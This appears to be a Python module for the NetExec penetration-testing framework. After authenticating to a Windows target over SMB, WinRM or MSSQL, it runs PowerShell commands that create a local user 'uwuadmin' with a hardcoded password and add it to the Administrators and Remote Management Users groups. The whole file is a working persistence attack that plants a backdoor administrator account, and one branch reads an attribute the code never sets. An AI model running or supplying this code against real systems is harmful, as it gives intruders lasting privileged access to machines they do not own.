#!/usr/bin/python3
from sys import exit
from nxc.helpers.misc import CATEGORY
from colorama import init, Fore
init(autoreset=True)

import warnings
import sys

if not sys.warnoptions:
    warnings.simplefilter("ignore", SyntaxWarning)

class NXCModule:
    name = "local-admin"
    description = "Creates a local administrator user on the target. uwuadmin:badPass123"
    supported_protocols = ["smb","winrm","mssql"]
    category = CATEGORY.PRIVILEGE_ESCALATION

    def options(self, context, module_options):
        self.username = "uwuadmin"
        self.password = "badPass123"
        
    def on_login(self, context, connection):
        ps_command = [
            f"net user {self.username} \"{self.password}\" /add",
            f"net localgroup administrators {self.username} /add",
            f"net localgroup \"Remote Management Users\" {self.username} /add",
        ]
        ps_command = '; '.join(ps_command)
        if connection.args.protocol.lower() != "winrm":
            if self.payload == "32":
                connection.ps_execute(ps_command, force_ps32=True)
            else:
                connection.ps_execute(ps_command, force_ps32=False)
        else:
            connection.ps_execute(ps_command)
        
        context.log.success(f"New Local Administrator Created: {self.username}:{self.password}")
